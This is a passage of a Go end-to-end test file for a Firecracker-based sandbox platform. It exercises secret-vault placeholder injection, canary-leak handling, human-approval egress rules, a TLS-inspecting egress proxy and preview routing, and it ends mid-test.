package compute_test

import (
	"bytes"
	"compress/gzip"
	"context"
	"crypto/tls"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log/slog"
	"net"
	"net/http"
	"net/netip"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"connectrpc.com/connect"
	"github.com/google/uuid"
	"github.com/stretchr/testify/require"

	computev1 "github.com/starsrc/bowl/gen/go/compute/v1"
	"github.com/starsrc/bowl/gen/go/compute/v1/computev1connect"
	computeapi "github.com/starsrc/bowl/internal/api/compute"
	"github.com/starsrc/bowl/internal/api/httpauth"
	"github.com/starsrc/bowl/internal/api/preview"
	"github.com/starsrc/bowl/internal/api/storage"
	"github.com/starsrc/bowl/internal/blk"
	"github.com/starsrc/bowl/internal/bowlvs"
	"github.com/starsrc/bowl/internal/cli"
	"github.com/starsrc/bowl/internal/computestore"
	"github.com/starsrc/bowl/internal/config"
	"github.com/starsrc/bowl/internal/disk"
	"github.com/starsrc/bowl/internal/egress"
	"github.com/starsrc/bowl/internal/firecracker"
	"github.com/starsrc/bowl/internal/guestproto"
	"github.com/starsrc/bowl/internal/rpc"
	"github.com/starsrc/bowl/internal/sandbox"
	"github.com/starsrc/bowl/internal/uffd"
)

type c9E2EVaultAdapter struct {
	vault *egress.SecretVault
}

func (a *c9E2EVaultAdapter) PutSecret(_ context.Context, req sandbox.PutSecretRequest) (sandbox.SecretInfo, error) {
	format := egress.GhostFormat(strings.ToLower(strings.TrimSpace(req.Format)))
	val := req.RealValue
	if req.IsCanary || format == egress.GhostFormatCanary {
		format = egress.GhostFormatCanary
		val = ""
	}
	rec, err := a.vault.Put(req.Name, val, req.AllowedHosts, format)
	if err != nil {
		if errors.Is(err, egress.ErrInvalidConfig) {
			return sandbox.SecretInfo{}, fmt.Errorf("%w: %w", sandbox.ErrInvalidRequest, err)
		}
		return sandbox.SecretInfo{}, err
	}
	return sandbox.SecretInfo{
		Name:         rec.Name,
		Placeholder:  rec.Placeholder,
		AllowedHosts: append([]string(nil), rec.AllowedHosts...),
		Format:       string(rec.Format),
		IsCanary:     rec.IsCanary,
		CreatedAt:    rec.CreatedAt,
		UpdatedAt:    rec.UpdatedAt,
	}, nil
}

func (a *c9E2EVaultAdapter) ListSecrets(_ context.Context) ([]sandbox.SecretInfo, error) {
	items := a.vault.List()
	out := make([]sandbox.SecretInfo, 0, len(items))
	for i := range items {
		out = append(out, sandbox.SecretInfo{
			Name:         items[i].Name,
			Placeholder:  items[i].Placeholder,
			AllowedHosts: append([]string(nil), items[i].AllowedHosts...),
			Format:       string(items[i].Format),
			IsCanary:     items[i].IsCanary,
			CreatedAt:    items[i].CreatedAt,
			UpdatedAt:    items[i].UpdatedAt,
		})
	}
	return out, nil
}

func (a *c9E2EVaultAdapter) DeleteSecret(_ context.Context, name string) error {
	if err := a.vault.Delete(name); err != nil {
		if errors.Is(err, egress.ErrSecretNotFound) {
			return fmt.Errorf("%w: %w", sandbox.ErrSecretNotFound, err)
		}
		return err
	}
	return nil
}

func (a *c9E2EVaultAdapter) ResolveSecrets(_ context.Context, names []string) ([]sandbox.BoundSecret, error) {
	bindings, err := a.vault.SlotBindingsFor(names)
	if err != nil {
		if errors.Is(err, egress.ErrSecretNotFound) {
			return nil, fmt.Errorf("%w: %w", sandbox.ErrSecretNotFound, err)
		}
		return nil, err
	}
	out := make([]sandbox.BoundSecret, 0, len(bindings))
	for i := range bindings {
		out = append(out, sandbox.BoundSecret{
			Name:         bindings[i].Name,
			Placeholder:  bindings[i].Placeholder,
			RealValue:    bindings[i].RealValue,
			AllowedHosts: append([]string(nil), bindings[i].AllowedHosts...),
			IsCanary:     bindings[i].IsCanary,
		})
	}
	return out, nil
}

type c9E2EPreviewAdapter struct {
	mgr *sandbox.Manager
}

func (a *c9E2EPreviewAdapter) ResolvePreview(ctx context.Context, sandboxID string, port uint16) (preview.Route, error) {
	r, err := a.mgr.ResolvePreview(ctx, sandboxID, port)
	if err != nil {
		return preview.Route{}, mapC9E2EPreviewErr(err)
	}
	return preview.Route{
		PreviewID:          r.PreviewID,
		SandboxID:          r.SandboxID,
		SandboxInstanceUID: r.SandboxInstanceUID,
		Port:               r.Port,
		Visibility:         preview.Visibility(r.Visibility),
		Token:              r.Token,
		URL:                r.URL,
	}, nil
}

func (a *c9E2EPreviewAdapter) DialPreviewByInstanceUID(ctx context.Context, instanceUID uuid.UUID, port uint16) (net.Conn, error) {
	conn, err := a.mgr.DialPreviewByInstanceUID(ctx, instanceUID, port)
	if err != nil {
		return nil, mapC9E2EPreviewErr(err)
	}
	return conn, nil
}

func mapC9E2EPreviewErr(err error) error {
	switch {
	case errors.Is(err, sandbox.ErrPreviewNotFound):
		return fmt.Errorf("%w: %w", preview.ErrPreviewNotFound, err)
	case errors.Is(err, sandbox.ErrInstanceUIDMismatch):
		return fmt.Errorf("%w: %w", preview.ErrInstanceUIDMismatch, err)
	case errors.Is(err, sandbox.ErrSandboxNotRunning), errors.Is(err, sandbox.ErrNotRunning):
		return fmt.Errorf("%w: %w", preview.ErrSandboxNotRunning, err)
	default:
		return err
	}
}

type c9InMemoryNetworkController struct {
	netnsPath string
	ipam      *bowlvs.IPAM
	slots     *egress.SlotTable
	genSeq    atomic.Uint64

	mu          sync.Mutex
	activeByTap map[string]bowlvs.Slot
}

func newC9InMemoryNetworkController(t *testing.T, clock *c7FakeClock) *c9InMemoryNetworkController {
	t.Helper()
	ipam, err := bowlvs.NewIPAM(bowlvs.IPAMConfig{
		IPv4CIDR: config.DefaultComputeNetworkCIDR,
		IPv6CIDR: config.DefaultComputeNetworkIPv6CIDR,
		Cooldown: 5 * time.Second,
		Now:      clock.Now,
	})
	require.NoError(t, err)
	return &c9InMemoryNetworkController{
		netnsPath:   "/run/netns/bowl-data",
		ipam:        ipam,
		slots:       egress.NewSlotTable(egress.SlotTableOptions{Now: clock.Now}),
		activeByTap: make(map[string]bowlvs.Slot),
	}
}

func (n *c9InMemoryNetworkController) NetNSPath() string { return n.netnsPath }
func (n *c9InMemoryNetworkController) Healthy() error    { return nil }

func (n *c9InMemoryNetworkController) Allocate(_ context.Context, req sandbox.NetworkAllocateRequest) (sandbox.NetworkAllocation, error) {
	slot, err := n.ipam.Allocate()
	if err != nil {
		return sandbox.NetworkAllocation{}, err
	}
	tapName := fmt.Sprintf("btap%x", req.SandboxInstanceUID[11:16])
	secrets := make([]sandbox.BoundSecret, len(req.Secrets))
	for i := range req.Secrets {
		secrets[i] = sandbox.BoundSecret{
			Name:         req.Secrets[i].Name,
			Placeholder:  req.Secrets[i].Placeholder,
			RealValue:    append([]byte(nil), req.Secrets[i].RealValue...),
			AllowedHosts: append([]string(nil), req.Secrets[i].AllowedHosts...),
			IsCanary:     req.Secrets[i].IsCanary,
		}
	}
	rules := make([]sandbox.HITLRule, len(req.HITLRules))
	for i := range req.HITLRules {
		rules[i] = sandbox.HITLRule{
			DomainPatterns: append([]string(nil), req.HITLRules[i].DomainPatterns...),
			Action:         req.HITLRules[i].Action,
			Timeout:        req.HITLRules[i].Timeout,
		}
	}
	n.mu.Lock()
	n.activeByTap[tapName] = slot
	n.mu.Unlock()
	return sandbox.NetworkAllocation{
		SandboxInstanceUID: req.SandboxInstanceUID,
		TapName:            tapName,
		SlotIPv4:           slot.NATIPv4.String(),
		SlotIPv6:           slot.NATIPv6.String(),
		GuestMAC:           net.HardwareAddr(slot.GuestMAC[:]).String(),
		Generation:         n.genSeq.Add(1),
		EgressPolicy:       req.EgressPolicy.Clone(),
		Secrets:            secrets,
		HITLRules:          rules,
		MITMEnabled:        req.MITMEnabled,
	}, nil
}

func (n *c9InMemoryNetworkController) BatchRegister(_ context.Context, allocs []sandbox.NetworkAllocation) error {
	bindings := make([]egress.SlotBinding, 0, len(allocs))
	for i := range allocs {
		a := allocs[i]
		pol := egress.Policy{
			MaxConns:  config.DefaultComputeEgressMaxConnsPerSandbox,
			MaxDNSQPS: config.DefaultComputeEgressMaxDNSQPSPerSandbox,
		}
		if a.EgressPolicy != nil {
			pol.DefaultDeny = a.EgressPolicy.DefaultDeny
			pol.AllowedCIDRs = append([]string(nil), a.EgressPolicy.AllowedCIDRs...)
			pol.DeniedCIDRs = append([]string(nil), a.EgressPolicy.DeniedCIDRs...)
			pol.AllowedDomains = append([]string(nil), a.EgressPolicy.AllowedDomains...)
			pol.DeniedDomains = append([]string(nil), a.EgressPolicy.DeniedDomains...)
			pol.AllowedPorts = append([]uint16(nil), a.EgressPolicy.AllowedPorts...)
			pol.DeniedPorts = append([]uint16(nil), a.EgressPolicy.DeniedPorts...)
		}
		secBindings := make([]egress.SlotSecretBinding, len(a.Secrets))
		for j := range a.Secrets {
			secBindings[j] = egress.SlotSecretBinding{
				Name:         a.Secrets[j].Name,
				Placeholder:  a.Secrets[j].Placeholder,
				RealValue:    append([]byte(nil), a.Secrets[j].RealValue...),
				AllowedHosts: append([]string(nil), a.Secrets[j].AllowedHosts...),
				IsCanary:     a.Secrets[j].IsCanary,
			}
		}
		hitlRules := make([]egress.HITLRule, len(a.HITLRules))
		for j := range a.HITLRules {
			hitlRules[j] = egress.HITLRule{
				DomainPatterns: append([]string(nil), a.HITLRules[j].DomainPatterns...),
				Action:         egress.HITLAction(a.HITLRules[j].Action),
				Timeout:        a.HITLRules[j].Timeout,
			}
		}
		bindings = append(bindings, egress.SlotBinding{
			SlotIPv4:           a.SlotIPv4,
			SlotIPv6:           a.SlotIPv6,
			SandboxInstanceUID: a.SandboxInstanceUID.String(),
			Generation:         a.Generation,
			Policy:             pol,
			Secrets:            secBindings,
			HITLRules:          hitlRules,
			MITMEnabled:        a.MITMEnabled,
		})
	}
	return n.slots.BatchUpsertSlots(bindings)
}

func (n *c9InMemoryNetworkController) Release(_ context.Context, alloc sandbox.NetworkAllocation) error {
	_ = n.slots.DeregisterSlot(egress.DeregisterSlotRequest{
		SlotIPv4:           alloc.SlotIPv4,
		SlotIPv6:           alloc.SlotIPv6,
		SandboxInstanceUID: alloc.SandboxInstanceUID.String(),
		Generation:         alloc.Generation,
	})
	n.mu.Lock()
	slot, ok := n.activeByTap[alloc.TapName]
	delete(n.activeByTap, alloc.TapName)
	n.mu.Unlock()
	if ok {
		n.ipam.Release(slot)
	}
	return nil
}

func (n *c9InMemoryNetworkController) GetDenialStats(_ context.Context, sandboxInstanceUID uuid.UUID) (sandbox.NetworkDenialStats, error) {
	entries := n.slots.GetDenialStats(sandboxInstanceUID.String())
	if len(entries) == 0 {
		return sandbox.NetworkDenialStats{}, nil
	}
	best := entries[0]
	var counts map[string]uint64
	if len(best.Counts) > 0 {
		counts = make(map[string]uint64, len(best.Counts))
		for k, v := range best.Counts {
			counts[string(k)] = v
		}
	}
	return sandbox.NetworkDenialStats{
		LastReason: string(best.LastReason),
		LastTarget: best.LastTarget,
		LastAt:     best.LastAt,
		Counts:     counts,
	}, nil
}

func (n *c9InMemoryNetworkController) CleanOrphanTAP(_ context.Context, _ string) error { return nil }

type c9E2EStack struct {
	t           *testing.T
	dir         string
	chrootBase  string
	cgroupRoot  string
	snapDir     string
	computeDir  string
	endpoint    string
	previewAddr string
	bearerToken string

	clock          *c7FakeClock
	node           *disk.NodeStore
	blkDrv         *e2eBlkDriver
	blkMgr         *blk.Manager
	computeStore   *computestore.Store
	vault          *egress.SecretVault
	mitmCA         *egress.MITMCA
	upstreamCA     *egress.MITMCA
	netCtrl        *c9InMemoryNetworkController
	eventClient    *egress.EventClient
	eventCancel    context.CancelFunc
	mgr            *sandbox.Manager
	rpcClient      computev1connect.ComputeServiceClient
	httpSrv        *http.Server
	serveDone      chan struct{}
	previewSrv     *http.Server
	previewDone    chan struct{}
	previewAppAddr string

	mu            sync.Mutex
	procs         map[string]*c8FakeVMProc
	execEnvsByVM  map[string][][]string
	nextPID       atomic.Int32
	nextStreamSeq atomic.Uint64
	stopped       sync.Once
}

func newC9E2EStack(t *testing.T, previewAppAddr string) *c9E2EStack {
	t.Helper()

	dir, err := os.MkdirTemp("/tmp", "c9e-*")
	require.NoError(t, err)
	t.Cleanup(func() { _ = os.RemoveAll(dir) })

	logger := slog.New(slog.NewTextHandler(io.Discard, nil))
	clock := newC7FakeClock()

	st := &c9E2EStack{
		t:              t,
		dir:            dir,
		chrootBase:     filepath.Join(dir, "j"),
		cgroupRoot:     filepath.Join(dir, "cg"),
		snapDir:        filepath.Join(dir, "snaps"),
		computeDir:     filepath.Join(dir, "c"),
		bearerToken:    "c9-e2e-bearer-token",
		clock:          clock,
		previewAppAddr: previewAppAddr,
		procs:          make(map[string]*c8FakeVMProc),
		execEnvsByVM:   make(map[string][][]string),
	}
	st.nextPID.Store(61000)

	st.node, err = disk.OpenNode(disk.NodeOptions{
		DataDir: filepath.Join(dir, "n"),
		Logger:  logger,
	})
	require.NoError(t, err)

	st.blkDrv = newE2EBlkDriver()
	st.blkMgr = blk.NewManagerWithDeps(
		st.node,
		func(diskID uuid.UUID, branch string, virtualSizeBytes uint64, readOnly bool, epoch uint64) blk.BlockBackend {
			return blk.NewNodeBackend(st.node, diskID, branch, virtualSizeBytes, readOnly, epoch)
		},
		st.blkDrv,
		logger,
	)

	st.computeStore, err = computestore.Open(computestore.Options{
		Dir:          st.computeDir,
		UIDPoolStart: 131000,
		UIDPoolEnd:   131100,
		Now:          clock.Now,
	})
	require.NoError(t, err)

	st.vault, err = egress.NewSecretVault(egress.SecretVaultOptions{
		Path:      filepath.Join(dir, "vault.enc"),
		MasterKey: "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
		Now:       clock.Now,
	})
	require.NoError(t, err)

	st.mitmCA, err = egress.NewEphemeralCA()
	require.NoError(t, err)
	st.upstreamCA, err = egress.NewEphemeralCA()
	require.NoError(t, err)

	st.netCtrl = newC9InMemoryNetworkController(t, clock)
	require.NoError(t, st.netCtrl.slots.SetCA(st.mitmCA.CertPEM(), st.mitmCA.KeyPEM()))

	var mgrPtr atomic.Pointer[sandbox.Manager]
	evParent, evChild := net.Pipe()
	st.eventClient = egress.NewEventClient(evChild)
	evCtx, evCancel := context.WithCancel(context.Background())
	st.eventCancel = evCancel
	evSrv := egress.NewEventServer(egress.EventServerOptions{
		OnCanaryLeak: func(ev egress.CanaryLeakEvent) {
			mgr := mgrPtr.Load()
			if mgr == nil {
				return
			}
			uid, parseErr := uuid.Parse(ev.SandboxInstanceUID)
			if parseErr != nil {
				return
			}
			_, _ = mgr.HandleCanaryLeak(context.Background(), sandbox.CanaryLeakEvent{
				SandboxInstanceUID: uid,
				Generation:         ev.Generation,
				SecretName:         ev.SecretName,
				TargetHost:         ev.TargetHost,
				Timestamp:          ev.Timestamp,
			})
		},
		OnHITLRequest: func(ctx context.Context, req egress.HITLRequest) (egress.HITLDecision, error) {
			mgr := mgrPtr.Load()
			if mgr == nil {
				return egress.HITLDecision{Approved: false, Reason: "manager not ready"}, nil
			}
			uid, _ := uuid.Parse(req.SandboxInstanceUID)
			dec, hErr := mgr.EvaluateHITL(ctx, sandbox.HITLRequest{
				SandboxInstanceUID: uid,
				Generation:         req.Generation,
				TargetHost:         req.TargetHost,
				Port:               req.Port,
				Method:             req.Method,
				Path:               req.Path,
				Timeout:            req.Timeout,
				Timestamp:          req.Timestamp,
			})
			return egress.HITLDecision{Approved: dec.Approved, Reason: dec.Reason}, hErr
		},
		Logger: logger,
	})
	go func() {
		_ = evSrv.ServeConn(evCtx, evParent)
		_ = evParent.Close()
	}()

	probe := firecracker.HostProbe{
		FirecrackerVersion: func(_ context.Context, _ string) (string, error) {
			return "Firecracker v1.17.0\nSupported API version: 1.17.0\n", nil
		},
		KernelRelease:    func() (string, error) { return "6.6.44-generic", nil },
		CheckCgroupV2:    func() error { return nil },
		DisableKSM:       func() error { return nil },
		CheckSchedCore:   func() error { return nil },
		IsolateCoreSched: func(_ int) error { return nil },
		DetectHostCPU: func() (firecracker.HostCPUInfo, error) {
			return firecracker.HostCPUInfo{Arch: firecracker.CPUArchAMD64, Vendor: firecracker.CPUVendorIntel}, nil
		},
	}

	driver := firecracker.NewDriver(firecracker.DriverOptions{
		Probe:      probe,
		CgroupRoot: st.cgroupRoot,
		ChrootPreparer: firecracker.ChrootPreparerFunc(func(_ context.Context, _ firecracker.VMSpec, l firecracker.ChrootLayout) error {
			return os.MkdirAll(filepath.Join(l.RootDir, "run"), 0o755)
		}),
		ProcessStarter: firecracker.ProcessStarterFunc(func(_ context.Context, _ string, args []string) (firecracker.ProcessHandle, error) {
			return st.startFakeVMProcess(args)
		}),
		APISocketTimeout: 3 * time.Second,
	})

	st.mgr, err = sandbox.NewManager(sandbox.ManagerOptions{
		Node:                     st.node,
		BlkManager:               st.blkMgr,
		ComputeStore:             st.computeStore,
		Driver:                   driver,
		FirecrackerBin:           "/usr/bin/firecracker",
		JailerBin:                "/usr/bin/jailer",
		KernelPath:               "/var/lib/bowl/vmlinux",
		BaseEROFSPath:            "/var/lib/bowl/base.erofs",
		BaseMountMode:            firecracker.BaseMountModeVirtioPmem,
		CPUTemplatePolicy:        firecracker.CPUTemplateAuto,
		ChrootBaseDir:            st.chrootBase,
		ParentCgroup:             "bowl",
		CgroupRoot:               st.cgroupRoot,
		DefaultVCPUs:             2,
		DefaultMemMiB:            512,
		SnapshotDir:              st.snapDir,
		GlobalBudget:             uffd.NewGlobalBudget(64 << 20),
		RestoreBackend:           firecracker.MemBackendUffd,
		Network:                  st.netCtrl,
		SecretVault:              &c9E2EVaultAdapter{vault: st.vault},
		HITLDefaultAction:        sandbox.HITLActionDeny,
		HITLTimeout:              5 * time.Second,
		PreviewDomain:            "preview.example.com",
		PreviewDefaultVisibility: sandbox.PreviewVisibilityPrivate,
		SocketChown:              func(_ string, _, _ int) error { return nil },
		Logger:                   logger,
		Now:                      clock.Now,
	})
	require.NoError(t, err)
	mgrPtr.Store(st.mgr)

	authCfg := config.AuthConfig{TokenVal: st.bearerToken}
	computeSrv, err := computeapi.New(computeapi.Params{
		Backend:      st.mgr,
		Auth:         authCfg,
		ReadMaxBytes: 128 << 10,
		Logger:       logger,
	})
	require.NoError(t, err)
	computePattern, computeHandler := computeSrv.HTTPHandler()

	storageSrv, err := storage.New(storage.Params{
		Config: config.ServerConfig{ServerHost: "127.0.0.1", ServerPort: 0},
		Auth:   authCfg,
		Node:   st.node,
		Logger: logger,
		ExtraRoutes: []storage.ExtraRoute{
			{
				Pattern:        computePattern,
				Handler:        computeHandler,
				ExemptMaxBytes: true,
			},
		},
	})
	require.NoError(t, err)

	ln, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)
	st.endpoint = "http://" + ln.Addr().String()
	st.httpSrv = storageSrv.HTTPServer()
	st.serveDone = make(chan struct{})
	go func() {
		defer close(st.serveDone)
		_ = st.httpSrv.Serve(ln)
	}()

	auth := httpauth.NewAuthenticator(authCfg)
	prevHandler, err := preview.NewHandler(preview.HandlerOptions{
		PreviewDomain: "preview.example.com",
		Backend:       &c9E2EPreviewAdapter{mgr: st.mgr},
		Authenticator: &auth,
		Logger:        logger,
	})
	require.NoError(t, err)
	prevLn, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)
	st.previewAddr = prevLn.Addr().String()
	st.previewSrv = &http.Server{Handler: prevHandler}
	st.previewDone = make(chan struct{})
	go func() {
		defer close(st.previewDone)
		_ = st.previewSrv.Serve(prevLn)
	}()

	st.rpcClient, err = rpc.NewComputeClientFromConfig(rpc.ClientConfig{
		Endpoint: st.endpoint,
		Token:    st.bearerToken,
	})
	require.NoError(t, err)

	t.Cleanup(st.shutdown)
	return st
}

func (st *c9E2EStack) shutdown() {
	st.stopped.Do(func() {
		stopCtx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
		defer cancel()
		_ = st.previewSrv.Shutdown(stopCtx)
		<-st.previewDone
		_ = st.httpSrv.Shutdown(stopCtx)
		<-st.serveDone
		_ = st.eventClient.Close()
		st.eventCancel()
		_ = st.mgr.StopAll(stopCtx)
		_ = st.blkMgr.DetachAll(stopCtx)
		_ = st.vault.Close()
		_ = st.computeStore.Close()
		_ = st.node.Close(stopCtx)
	})
}

func (st *c9E2EStack) runCLI(args ...string) (code int, stdout, stderr string) {
	fullArgs := append([]string{"--endpoint", st.endpoint, "--token", st.bearerToken}, args...)
	var outBuf, errBuf bytes.Buffer
	exitCode := cli.Execute(fullArgs, &outBuf, &errBuf)
	return exitCode, outBuf.String(), errBuf.String()
}

func (st *c9E2EStack) runCLIJSON(dst any, args ...string) (code int, stdout, stderr string) {
	fullArgs := append([]string{"--json"}, args...)
	exitCode, outStr, errStr := st.runCLI(fullArgs...)
	if exitCode == 0 && dst != nil {
		require.NoError(st.t, json.Unmarshal([]byte(outStr), dst), "stdout=%s stderr=%s", outStr, errStr)
	}
	return exitCode, outStr, errStr
}

func (st *c9E2EStack) startFakeVMProcess(args []string) (firecracker.ProcessHandle, error) {
	var vmID string
	for i := 0; i+1 < len(args); i++ {
		if args[i] == "--id" {
			vmID = args[i+1]
			break
		}
	}
	if vmID == "" {
		return nil, errors.New("missing --id in jailer args")
	}

	rootDir := filepath.Join(st.chrootBase, "firecracker", vmID, "root")
	runDir := filepath.Join(rootDir, "run")
	if err := os.MkdirAll(runDir, 0o755); err != nil {
		return nil, err
	}

	apiSock := filepath.Join(runDir, "firecracker.socket")
	_ = os.Remove(apiSock)
	apiLn, err := net.Listen("unix", apiSock)
	if err != nil {
		return nil, err
	}

	memPayload := make([]byte, 3*uffd.DefaultPageSize)
	copy(memPayload, "C9-E2E-PAGE-0")

	apiSrv := &http.Server{Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		raw, _ := io.ReadAll(r.Body)
		_ = r.Body.Close()

		var body map[string]any
		if len(raw) > 0 {
			dec := json.NewDecoder(bytes.NewReader(raw))
			dec.UseNumber()
			_ = dec.Decode(&body)
		}
		if r.Method == http.MethodGet && r.URL.Path == "/version" {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusOK)
			_ = json.NewEncoder(w).Encode(map[string]string{"firecracker_version": "1.17.0"})
			return
		}
		if r.Method == http.MethodPut && r.URL.Path == "/snapshot/create" {
			snapRel, _ := body["snapshot_path"].(string)
			memRel, _ := body["mem_file_path"].(string)
			snapType, _ := body["snapshot_type"].(string)
			_ = os.WriteFile(filepath.Join(rootDir, snapRel), []byte("vmstate-"+snapType+"-"+vmID), 0o600)
			_ = os.WriteFile(filepath.Join(rootDir, memRel), memPayload, 0o600)
		}
		w.WriteHeader(http.StatusNoContent)
	})}
	go func() {
		_ = apiSrv.Serve(apiLn)
	}()

	vsockPath := filepath.Join(rootDir, "v.sock")
	_ = os.Remove(vsockPath)
	vsockLn, err := net.Listen("unix", vsockPath)
	if err != nil {
		_ = apiSrv.Close()
		_ = apiLn.Close()
		return nil, err
	}

	vmCtx, vmCancel := context.WithCancel(context.Background())
	var (
		muxMu   sync.Mutex
		dataMux *guestproto.DataMux
	)

	ctrlSrv := guestproto.NewControlServer(func(reqCtx context.Context, method string, params json.RawMessage) (any, error) {
		switch method {
		case guestproto.MethodPing:
			return guestproto.PingResponse{PID: 1, Ready: true, WorkspaceMounted: true}, nil
		case guestproto.MethodQuiesce:
			return guestproto.QuiesceResponse{}, nil
		case guestproto.MethodThaw:
			return guestproto.ThawResponse{}, nil
		case guestproto.MethodPostRestore:
			return guestproto.PostRestoreResponse{}, nil
		case guestproto.MethodExecStart:
			var req guestproto.ExecStartRequest
			_ = json.Unmarshal(params, &req)
			st.mu.Lock()
			st.execEnvsByVM[vmID] = append(st.execEnvsByVM[vmID], append([]string(nil), req.Env...))
			st.mu.Unlock()
			return guestproto.ExecStartResponse{ProcID: "proc-1", PID: 1001, StdoutStreamID: 0, StderrStreamID: 0}, nil
		case guestproto.MethodProcWait:
			return guestproto.ProcWaitResponse{ProcID: "proc-1", PID: 1001, ExitCode: 0, Exited: true}, nil
		case guestproto.MethodPreviewDial:
			var req guestproto.PreviewDialRequest
			if err := json.Unmarshal(params, &req); err != nil {
				return nil, err
			}
			muxMu.Lock()
			m := dataMux
			muxMu.Unlock()
			if m == nil {
				return nil, errors.New("data mux unavailable")
			}
			targetAddr := st.previewAppAddr
			if targetAddr == "" {
				return nil, errors.New("no preview app target configured")
			}
			dialer := net.Dialer{Timeout: 3 * time.Second}
			upConn, dErr := dialer.DialContext(reqCtx, "tcp", targetAddr)
			if dErr != nil {
				return nil, dErr
			}
			streamID := st.nextStreamSeq.Add(1) + 100
			stream := m.OpenStream(streamID)
			sConn := guestproto.NewStreamConn(stream, nil, nil)
			go func() {
				var wg sync.WaitGroup
				wg.Go(func() {
					_, _ = io.Copy(upConn, sConn)
					if cw, ok := upConn.(interface{ CloseWrite() error }); ok {
						_ = cw.CloseWrite()
					}
				})
				wg.Go(func() {
					_, _ = io.Copy(sConn, upConn)
					_ = sConn.CloseWrite()
				})
				wg.Wait()
				_ = upConn.Close()
				_ = sConn.Close()
			}()
			return guestproto.PreviewDialResponse{StreamID: streamID}, nil
		default:
			return map[string]any{}, nil
		}
	}, guestproto.ControlServerOptions{})

	go func() {
		for {
			conn, aErr := vsockLn.Accept()
			if aErr != nil {
				return
			}
			go func(c net.Conn) {
				port, hErr := guestproto.AcceptHybridVsock(c)
				if hErr != nil {
					_ = c.Close()
					return
				}
				switch port {
				case guestproto.DefaultControlPort:
					_ = ctrlSrv.ServeConn(vmCtx, c)
				case guestproto.DefaultDataPort:
					m := guestproto.NewDataMux(c, guestproto.DataMuxOptions{
						MaxFrameBytes:   16 << 10,
						InitialWindow:   64 << 10,
						MaxStreamBuffer: 256 << 10,
					})
					muxMu.Lock()
					dataMux = m
					muxMu.Unlock()
					<-vmCtx.Done()
					_ = m.Close()
				default:
					_ = c.Close()
				}
			}(conn)
		}
	}()

	proc := &c8FakeVMProc{
		pid:    int(st.nextPID.Add(1)),
		exitCh: make(chan struct{}),
		onKill: func() {
			vmCancel()
			_ = vsockLn.Close()
			_ = apiSrv.Close()
			_ = apiLn.Close()
		},
	}
	st.mu.Lock()
	st.procs[vmID] = proc
	st.mu.Unlock()
	return proc, nil
}

func mustMapString(t *testing.T, m map[string]any, key string) string {
	t.Helper()
	v, ok := m[key].(string)
	require.True(t, ok, "expected string for key %q in %v", key, m)
	return v
}

func mustSandboxSlotIPv4(t *testing.T, m map[string]any) string {
	t.Helper()
	netObj, ok := m["network"].(map[string]any)
	require.True(t, ok, "expected network object in %v", m)
	return mustMapString(t, netObj, "slot_ipv4")
}

func startC9MockHTTPSUpstream(t *testing.T, upstreamCA *egress.MITMCA, host string, handler http.Handler) (addr string, stop func()) {
	t.Helper()
	leaf, err := upstreamCA.SignLeaf(host)
	require.NoError(t, err)
	rawLn, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)
	tlsLn := tls.NewListener(rawLn, &tls.Config{
		MinVersion:   tls.VersionTLS12,
		Certificates: []tls.Certificate{leaf},
		NextProtos:   []string{"http/1.1"},
	})
	srv := &http.Server{Handler: handler}
	go func() {
		_ = srv.Serve(tlsLn)
	}()
	return rawLn.Addr().String(), func() {
		_ = srv.Close()
		_ = tlsLn.Close()
	}
}

func (st *c9E2EStack) startMITMProxyForSlot(
	t *testing.T,
	slotIPv4 string,
	destIP string,
	destHost string,
	upstreamAddr string,
) (proxyAddr string, stop func()) {
	t.Helper()
	slotAddr := netip.MustParseAddr(slotIPv4)
	snap, ok := st.netCtrl.slots.Lookup(slotAddr)
	require.True(t, ok, "slot %s must exist in egress slot table", slotIPv4)
	st.netCtrl.slots.RememberResolvedDomain(slotAddr, snap.Generation, netip.MustParseAddr(destIP), destHost)

	handler := egress.NewMITMConnHandler(egress.MITMHandlerOptions{
		CASource:          st.netCtrl.slots.CA,
		UpstreamTLSConfig: &tls.Config{MinVersion: tls.VersionTLS12, RootCAs: st.upstreamCA.CertPool()},
		Events:            st.eventClient,
	})
	dialer := egress.UpstreamDialerFunc(func(ctx context.Context, network, _ string) (net.Conn, error) {
		var d net.Dialer
		return d.DialContext(ctx, network, upstreamAddr)
	})

	ln, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)
	proxy := egress.NewTCPProxy(egress.TCPProxyOptions{
		Slots:       st.netCtrl.slots,
		Dialer:      dialer,
		ConnHandler: handler,
		PeerAddrFunc: func(_ net.Conn) (netip.AddrPort, error) {
			return netip.AddrPortFrom(slotAddr, 52000), nil
		},
		OrigDstFunc: func(_ net.Conn) (netip.AddrPort, error) {
			return netip.AddrPortFrom(netip.MustParseAddr(destIP), 443), nil
		},
		SniffTimeout: 150 * time.Millisecond,
	})

	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan struct{})
	go func() {
		defer close(done)
		_ = proxy.Serve(ctx, ln)
	}()
	return ln.Addr().String(), func() {
		cancel()
		_ = ln.Close()
		<-done
	}
}

func (st *c9E2EStack) newMITMHTTPClient(proxyAddr, serverName string) *http.Client {
	return &http.Client{
		Transport: &http.Transport{
			DisableKeepAlives: true,
			TLSClientConfig: &tls.Config{
				MinVersion: tls.VersionTLS12,
				RootCAs:    st.mitmCA.CertPool(),
				ServerName: serverName,
			},
			DialContext: func(ctx context.Context, network, _ string) (net.Conn, error) {
				var d net.Dialer
				return d.DialContext(ctx, network, proxyAddr)
			},
		},
	}
}

func TestC9Step72_E2E_GivenSecretCRUDAndCreateSandbox_ThenInjectsGhostPlaceholderSubstitutesOnAllowedHostAndScrubsMultiEncoding(t *testing.T) {
	st := newC9E2EStack(t, "")
	realSecret := "sk-live-e2e+secret/token=99"

	var putOut map[string]any
	code, rawOut, stderr := st.runCLIJSON(
		&putOut,
		"sandbox", "secret", "set", "OPENAI_API_KEY",
		"--value", realSecret,
		"--allow-host", "api.openai.com",
